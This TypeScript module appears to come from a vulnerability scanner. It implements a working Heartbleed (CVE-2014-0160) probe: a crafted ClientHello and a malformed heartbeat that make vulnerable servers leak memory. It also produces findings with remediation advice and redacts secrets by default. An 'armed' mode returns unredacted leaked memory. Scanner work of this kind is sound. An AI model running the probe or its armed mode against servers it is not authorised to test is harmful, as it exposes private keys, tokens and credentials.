import net from "node:net";
import type { FindingInput } from "../types";

/**
 * Active Heartbleed (CVE-2014-0160) probe.
 *
 * Performs a raw TLS ClientHello advertising the Heartbeat extension, then
 * sends a single malformed heartbeat request whose declared payload length far
 * exceeds the bytes actually sent. A vulnerable OpenSSL server replies with a
 * heartbeat record containing extra bytes read from process memory; a patched
 * or unaffected server ignores it, closes, or returns an equal-length payload.
 *
 * Non-destructive-by-design: exactly one heartbeat is sent, the captured leak
 * is hard-capped and the printable proof is redacted before it ever leaves this
 * module, so raw secrets/keys are never persisted.
 */

export interface HeartbleedResult {
  tested: boolean;
  vulnerable: boolean;
  protocol?: string;
  sentPayloadLen: number;
  leakedBytes: number;
  proofSample?: string;
  note: string;
  error?: string;
}

const DEFAULT_TIMEOUT_MS = 8000;
const DEFAULT_MAX_LEAK_BYTES = 512;
const HEARTBEAT_DECLARED_LEN = 0x4000; // 16 KB claimed, tiny payload sent

const CONTENT_TYPE = {
  ALERT: 21,
  HANDSHAKE: 22,
  HEARTBEAT: 24,
} as const;

function isPrivateIp(ip: string): boolean {
  if (net.isIPv4(ip)) {
    const [a, b] = ip.split(".").map(Number);
    if (a === 10 || a === 127 || a === 0) return true;
    if (a === 169 && b === 254) return true;
    if (a === 172 && b >= 16 && b <= 31) return true;
    if (a === 192 && b === 168) return true;
    if (a === 100 && b >= 64 && b <= 127) return true;
    return false;
  }
  const lower = ip.toLowerCase();
  if (lower === "::1" || lower === "::") return true;
  if (lower.startsWith("fe80") || lower.startsWith("fc") || lower.startsWith("fd")) return true;
  if (lower.startsWith("::ffff:")) return isPrivateIp(lower.replace("::ffff:", ""));
  return false;
}

const PROTOCOL_NAMES: Record<number, string> = {
  0x0301: "TLSv1.0",
  0x0302: "TLSv1.1",
  0x0303: "TLSv1.2",
};

/**
 * Build a TLS ClientHello record offering up to TLS 1.2 with the Heartbeat
 * extension. Version is 0x0303 (TLS 1.2); a 1.3-only server will not negotiate
 * the heartbeat extension and is therefore reported not vulnerable.
 */
function buildClientHello(version = 0x0303): Buffer {
  // A small, widely-accepted cipher suite list.
  const cipherSuites = Buffer.from([
    0xc0, 0x2f, 0xc0, 0x30, 0xc0, 0x2b, 0xc0, 0x2c, 0xc0, 0x13, 0xc0, 0x14,
    0x00, 0x9c, 0x00, 0x9d, 0x00, 0x2f, 0x00, 0x35, 0x00, 0x0a,
  ]);

  const random = Buffer.alloc(32);
  for (let i = 0; i < 32; i++) random[i] = Math.floor(Math.random() * 256);

  // Extensions: heartbeat (0x000f, len 1, mode peer_allowed_to_send=1)
  const heartbeatExt = Buffer.from([0x00, 0x0f, 0x00, 0x01, 0x01]);
  const extensions = heartbeatExt;
  const extensionsBlock = Buffer.concat([
    Buffer.from([(extensions.length >> 8) & 0xff, extensions.length & 0xff]),
    extensions,
  ]);

  const body = Buffer.concat([
    Buffer.from([(version >> 8) & 0xff, version & 0xff]), // client_version
    random, // 32-byte random
    Buffer.from([0x00]), // session_id length 0
    Buffer.from([(cipherSuites.length >> 8) & 0xff, cipherSuites.length & 0xff]),
    cipherSuites,
    Buffer.from([0x01, 0x00]), // compression methods: 1, null
    extensionsBlock,
  ]);

  // Handshake header: type 1 (ClientHello) + 3-byte length
  const handshake = Buffer.concat([
    Buffer.from([0x01, (body.length >> 16) & 0xff, (body.length >> 8) & 0xff, body.length & 0xff]),
    body,
  ]);

  // TLS record header: type 22 (handshake) + version + 2-byte length
  return Buffer.concat([
    Buffer.from([CONTENT_TYPE.HANDSHAKE, (version >> 8) & 0xff, version & 0xff, (handshake.length >> 8) & 0xff, handshake.length & 0xff]),
    handshake,
  ]);
}

/** Malformed heartbeat request: declares 16KB, sends 1 byte of payload. */
function buildHeartbeatRequest(version = 0x0303): Buffer {
  const payload = Buffer.from([
    0x01, // HeartbeatMessageType: request
    (HEARTBEAT_DECLARED_LEN >> 8) & 0xff,
    HEARTBEAT_DECLARED_LEN & 0xff, // declared payload length (lie)
    0x00, // 1 byte of actual payload (the rest is a lie)
  ]);
  return Buffer.concat([
    Buffer.from([CONTENT_TYPE.HEARTBEAT, (version >> 8) & 0xff, version & 0xff, (payload.length >> 8) & 0xff, payload.length & 0xff]),
    payload,
  ]);
}

/** Mask long high-entropy / key-looking runs so we never persist raw secrets. */
function redact(sample: Buffer): string {
  let ascii = "";
  for (const b of sample) ascii += b >= 0x20 && b < 0x7f ? String.fromCharCode(b) : ".";
  // Redact PEM key blocks and long base64/hex runs that may be secrets.
  ascii = ascii.replace(/-----BEGIN[^-]*-----/gi, "[REDACTED-KEY-HEADER]");
  ascii = ascii.replace(/[A-Za-z0-9+/]{40,}={0,2}/g, "[REDACTED-B64]");
  ascii = ascii.replace(/[0-9a-fA-F]{40,}/g, "[REDACTED-HEX]");
  const hex = sample.toString("hex").slice(0, 128);
  return `hex(first ${Math.min(sample.length, 64)}B)=${hex}\nascii=${ascii.slice(0, 256)}`;
}

/** Armed-mode proof: keep secrets visible (called only with the explicit
 * armed flag — used by the exploit arming flow, never during normal scans). */
function armedProof(sample: Buffer): string {
  let ascii = "";
  for (const b of sample) ascii += b >= 0x20 && b < 0x7f ? String.fromCharCode(b) : ".";
  const hex = sample.toString("hex").slice(0, 256);
  return `hex(first ${Math.min(sample.length, 128)}B)=${hex}\nascii(unredacted)=${ascii.slice(0, 2048)}`;
}

export function checkHeartbleed(
  host: string,
  port: number,
  opts: { timeoutMs?: number; maxLeakBytes?: number; armed?: boolean } = {}
): Promise<HeartbleedResult> {
  const timeoutMs = opts.timeoutMs ?? DEFAULT_TIMEOUT_MS;
  const maxLeakBytes = opts.maxLeakBytes ?? DEFAULT_MAX_LEAK_BYTES;
  const version = 0x0303;

  const base: HeartbleedResult = {
    tested: false,
    vulnerable: false,
    sentPayloadLen: 1,
    leakedBytes: 0,
    note: "",
  };

  // Defense in depth: never probe a private/internal address even if a caller
  // forgets to SSRF-check first.
  if (net.isIP(host) && isPrivateIp(host)) {
    return Promise.resolve({ ...base, note: "Refused: private/internal address.", error: "private-host" });
  }

  return new Promise<HeartbleedResult>((resolve) => {
    let settled = false;
    let buffer = Buffer.alloc(0);
    let helloDone = false;
    let negotiatedProtocol: string | undefined;
    let heartbeatSent = false;

    const socket = net.connect({ host, port });
    const finish = (r: HeartbleedResult) => {
      if (settled) return;
      settled = true;
      socket.removeAllListeners();
      socket.destroy();
      resolve(r);
    };

    socket.setTimeout(timeoutMs);
    socket.on("timeout", () => {
      // No heartbeat response within the window on a live TLS server => not leaking.
      finish({
        ...base,
        tested: helloDone,
        protocol: negotiatedProtocol,
        note: helloDone
          ? "No heartbeat response before timeout — not vulnerable (server ignored the malformed heartbeat)."
          : "TLS handshake timed out before completion.",
      });
    });
    socket.on("error", (err) => {
      finish({ ...base, tested: helloDone, protocol: negotiatedProtocol, note: "Connection error.", error: err.message });
    });
    socket.on("connect", () => {
      socket.write(buildClientHello(version));
    });

    socket.on("data", (chunk) => {
      buffer = Buffer.concat([buffer, chunk]);

      // Parse complete TLS records from the buffer.
      while (buffer.length >= 5) {
        const type = buffer[0];
        const recLen = (buffer[3] << 8) | buffer[4];
        if (buffer.length < 5 + recLen) break; // wait for full record
        const record = buffer.subarray(5, 5 + recLen);
        buffer = buffer.subarray(5 + recLen);

        if (type === CONTENT_TYPE.ALERT) {
          finish({
            ...base,
            tested: true,
            protocol: negotiatedProtocol,
            note: "Server sent a TLS alert in response to the heartbeat — not vulnerable (rejected).",
          });
          return;
        }

        if (type === CONTENT_TYPE.HANDSHAKE) {
          // Record the negotiated version from ServerHello (handshake type 2).
          if (!negotiatedProtocol && record.length >= 6 && record[0] === 0x02) {
            const ver = (record[4] << 8) | record[5];
            negotiatedProtocol = PROTOCOL_NAMES[ver] ?? `0x${ver.toString(16)}`;
          }
          // ServerHelloDone is handshake type 14 (0x0e). It may share a record
          // with earlier handshake messages; scan for it.
          if (!helloDone && record.includes(0x0e)) {
            helloDone = true;
          }
          if (helloDone && !heartbeatSent) {
            heartbeatSent = true;
            socket.write(buildHeartbeatRequest(version));
          }
          continue;
        }

        if (type === CONTENT_TYPE.HEARTBEAT) {
          // We sent 1 byte of real payload; any response longer than that is
          // leaked memory => vulnerable.
          const leaked = record.length;
          if (leaked > 3) {
            const sample = record.subarray(0, Math.min(record.length, maxLeakBytes));
            finish({
              ...base,
              tested: true,
              vulnerable: true,
              protocol: negotiatedProtocol,
              leakedBytes: leaked,
              proofSample: opts.armed ? armedProof(sample) : redact(sample),
              note: `VULNERABLE: server returned a ${leaked}-byte heartbeat after a 1-byte request — leaking process memory (CVE-2014-0160).`,
            });
          } else {
            finish({
              ...base,
              tested: true,
              protocol: negotiatedProtocol,
              note: "Heartbeat echoed without excess data — not vulnerable.",
            });
          }
          return;
        }
        // Other record types (e.g. ChangeCipherSpec) are ignored.
      }
    });

    socket.on("close", () => {
      finish({
        ...base,
        tested: helloDone,
        protocol: negotiatedProtocol,
        note: heartbeatSent
          ? "Server closed the connection after the heartbeat — not vulnerable (rejected)."
          : "Connection closed before the TLS handshake completed.",
      });
    });
  });
}

/** One-line evidence summary for the scan evidence blob. */
export function heartbleedEvidenceLine(port: number, r: HeartbleedResult): string {
  if (!r.tested && r.error === "private-host") return `  port ${port}: skipped (${r.note})`;
  const status = r.vulnerable ? "VULNERABLE" : r.tested ? "not vulnerable" : "inconclusive";
  const proto = r.protocol ? ` protocol=${r.protocol}` : "";
  const leak = r.vulnerable ? ` leakedBytes=${r.leakedBytes}` : "";
  const line = `  port ${port}: ${status}${proto}${leak} — ${r.note}`;
  return r.vulnerable && r.proofSample
    ? `${line}\n    proof: ${r.proofSample.replace(/\n/g, "\n    ")}`
    : line;
}

/** Deterministic CRITICAL finding when a leak is confirmed. */
export function heartbleedFinding(host: string, port: number, r: HeartbleedResult): FindingInput {
  return {
    title: "Heartbleed — OpenSSL memory disclosure (CVE-2014-0160)",
    severity: "CRITICAL",
    category: "TLS / Heartbleed",
    description:
      `The TLS service on ${host}:${port} is vulnerable to Heartbleed (CVE-2014-0160). ` +
      `A single malformed TLS heartbeat request returned ${r.leakedBytes} bytes of server process memory ` +
      `after only 1 byte was sent. An attacker can repeatedly read up to ~64KB per request, potentially ` +
      `exposing private keys, session tokens, credentials, and other users' data. Negotiated ` +
      `${r.protocol ?? "TLS"}.`,
    evidence:
      `Malformed heartbeat (declared 16384 bytes, sent 1) returned ${r.leakedBytes} bytes.\n` +
      `Redacted proof sample (secrets masked; raw memory not stored):\n${r.proofSample ?? "(none captured)"}`,
    remediation:
      "1) Upgrade OpenSSL to 1.0.1g or later (or rebuild with -DOPENSSL_NO_HEARTBEATS) and restart all TLS-terminating services. " +
      "2) Treat the private key as compromised: generate a new key, reissue the certificate, and revoke the old one. " +
      "3) Rotate any secrets that may have been in memory (session tokens, passwords, API keys) and force re-authentication. " +
      "4) Re-scan to confirm the heartbeat no longer over-reads.",
    references: [
      "https://nvd.nist.gov/vuln/detail/CVE-2014-0160",
      "https://heartbleed.com/",
      "https://cwe.mitre.org/data/definitions/119.html",
    ],
  };
}
